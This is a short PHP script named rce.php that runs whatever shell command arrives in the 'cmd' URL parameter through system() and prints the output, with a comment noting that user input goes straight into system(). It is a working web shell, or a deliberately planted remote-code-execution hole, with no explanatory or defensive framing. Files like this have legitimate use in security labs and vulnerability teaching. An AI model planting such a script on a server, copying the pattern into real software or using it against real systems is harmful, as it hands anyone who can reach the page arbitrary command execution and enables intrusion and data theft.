<?php
//rce.php
$cmd = $_GET['cmd'] ?? 'id';

echo "<h2>Executing : " . htmlspecialchars($cmd) . "</h2>";
echo "<pre>";
//direct user input into system()
system($cmd);
echo "</pre>";
